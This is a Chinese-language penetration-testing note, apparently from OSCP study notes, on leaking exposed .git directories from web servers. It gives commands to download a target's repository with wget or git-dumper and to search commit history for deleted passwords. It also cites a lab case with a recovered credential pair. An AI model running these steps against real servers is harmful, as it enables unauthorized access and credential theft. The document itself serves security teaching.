# 💥 Git 儲存庫洩漏與提交歷史紀錄洩漏 (git-leakage)

本文件說明 Web 伺服器部署時未妥善隱藏 `.git` 資料夾所導致的儲存庫洩漏原理、資訊收集、原始碼還原與 Git Commit 歷史紀錄尋找敏感資訊的手法。

---

## 🔍 漏洞成因與原理

開發人員在部署網站時，若將整個專案版本控制目錄 `.git/` 直接同步至 Web 根目錄下，且 Web 伺服器（如 Apache / Nginx）未限制對 `.git` 目錄的存取，外部攻擊者即可透過 HTTP 請求直接存取並下載 `.git` 資料夾內的所有 Commit 變更、Object 物件與歷史日誌。

由於 Git 歷史紀錄會永久保存過往新增過但後續被刪除的程式碼或設定檔（如資料庫連線檔 `database.php`、`config.json` 等），攻擊者只需還原或切換至歷史 commit，即可挖出刪除的明文帳號、密碼、API Token 等敏感資訊。

> [!NOTE]
> 可以使用 Nmap `http-git` 腳本或 `dirsearch` / `feroxbuster` 發現暴露的 `.git` 目錄。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
* **Nmap 掃描**：
  ```bash
  nmap -Pn -sVC -p 80 <TARGET_IP>
  ```
* **下載 `.git` 目錄**：
  ```bash
  wget -r -np http://<TARGET_IP>/.git/
  # 或使用 git-dumper 工具
  git-dumper http://<TARGET_IP>/.git/ website_git
  ```

### 2. Commit 歷史紀錄枚舉與敏感憑證挖掘
1. **檢視提交歷史日誌 (git log)**：
   ```bash
   cd website_git
   git log --oneline --all
   ```
2. **檢視特定 Commit 之詳細變更紀錄 (git show)**：
   ```bash
   git show <COMMIT_HASH>
   ```
3. **搜尋含有密碼或 sensitive 關鍵字的檔案與歷史**：
   ```bash
   git log -p -S "password"
   git log -p -S "database"
   ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[OSCP-A]]（對 `192.168.x.144` 主機掃描發現 `.git` 目錄洩漏，利用 `wget` 下載後查看 `git log` 與 `git show` 發現過往 Commit 中被刪除的 `database.php` 檔案，取得 `stuart:BreakingBad92` 憑證成功透過 SSH 登入）。
